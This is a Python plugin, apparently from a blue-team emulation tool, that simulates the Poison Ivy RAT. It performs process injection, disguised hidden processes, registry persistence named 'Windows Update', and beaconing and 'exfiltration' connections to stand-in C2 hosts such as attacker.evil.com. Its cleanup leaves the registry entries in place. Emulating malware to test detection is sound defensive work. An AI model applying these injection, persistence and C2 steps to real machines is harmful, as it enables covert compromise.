"""
Plugin Poison Ivy - Simula comportamento do RAT Poison Ivy
"""

import time
import random
from typing import Dict, Any
from core.plugin_base import PluginBase
from utils.network import NetworkSimulator
from utils.process import ProcessSimulator
from utils.registry import RegistrySimulator
import winreg


class PoisonIvyPlugin(PluginBase):
    """Simula comportamentos do Poison Ivy (RAT malicioso)."""

    def __init__(self):
        super().__init__()
        self.network = NetworkSimulator()
        self.process = ProcessSimulator()
        self.registry = RegistrySimulator()
        self.config = {}

    def get_metadata(self) -> Dict[str, Any]:
        return {
            'name': 'Poison Ivy',
            'version': '2.3.5',
            'description': 'Simula comportamento de Poison Ivy RAT - Malicioso',
            'type': 'rat',
            'author': 'Blueteam',
            'behaviors': [
                'Ofuscação de processos',
                'Injeção em processos legítimos',
                'Comunicação C2 em porta alternativa',
                'Dormência intermitente',
                'Exfiltração de dados periódica',
                'Modificação agressiva do registro',
                'Persistência multimodal'
            ]
        }

    def initialize(self, config: Dict[str, Any] = None) -> bool:
        """Inicializa o plugin Poison Ivy."""
        try:
            self.config = config or {}
            self.log_info("Poison Ivy plugin inicializado")
            return True
        except Exception as e:
            self.log_error(f"Erro ao inicializar: {str(e)}")
            return False

    def execute(self, duration: int = 60, *args, **kwargs) -> bool:
        """Executa simulação do Poison Ivy RAT."""
        try:
            self.log_info(f"Iniciando simulação Poison Ivy por {duration}s")

            # C2 servers (típicos de Poison Ivy)
            c2_hosts = [
                ("192.168.1.100", 4444),
                ("attacker.evil.com", 8080),
            ]

            # Simula injeção em processos legítimos
            self.log_info("Injetando em processos legítimos")
            procs = self.process.enumerate_processes()
            if len(procs) > 0:
                target_pid = procs[random.randint(0, len(procs)-1)][0]
                self.process.inject_thread(target_pid, r"C:\Temp\malware.dll")

            # Simula criação de processos com nomes disfarçados
            self.log_info("Criando processos ofuscados")
            self.process.create_hidden_process("svchost.exe", [])
            self.process.create_hidden_process("explorer.exe", [])

            # Simula modificações agressivas no registro (persistência)
            self.log_info("Criando mecanismos de persistência")
            self.registry.add_to_startup("Windows Update", "C:\\Temp\\malware.exe")
            self.registry.add_to_runonce("System Check", "C:\\Temp\\checker.exe")
            
            # Shell extensions para persistência
            self.registry.create_shell_extension("MalwareExt")

            # Simula comunicação C2 - inicial
            self.log_info("Conectando ao C2")
            for host, port in c2_hosts:
                self.network.create_tcp_connection(host, port, timeout=2)
                time.sleep(random.randint(1, 3))

            # Simula dormência (comportamento típico de RAT)
            self.log_info("Entrando em dormência simulada")
            time.sleep(min(5, duration // 2))

            # Simula exfiltração de dados
            self.log_info("Simulando exfiltração de dados")
            self.network.create_tcp_connection("192.168.1.100", 4444, timeout=2)

            # Simula tráfego C2 irregular (não periódico)
            self.log_info("Simulando comunicação C2 irregular")
            for _ in range(random.randint(3, 6)):
                host, port = random.choice(c2_hosts)
                self.network.create_tcp_connection(host, port, timeout=2)
                time.sleep(random.randint(2, 5))

            self.log_info("Simulação Poison Ivy concluída")
            return True

        except Exception as e:
            self.log_error(f"Erro na execução: {str(e)}")
            return False

    def cleanup(self) -> bool:
        """Limpa recursos do plugin."""
        try:
            self.network.stop()
            self.network.close_all_connections()
            self.process.cleanup_spawned_processes()
            # Nota: registry cleanup é destrutivo, desabilitado
            self.log_info("Limpeza concluída")
            return True
        except Exception as e:
            self.log_error(f"Erro na limpeza: {str(e)}")
            return False
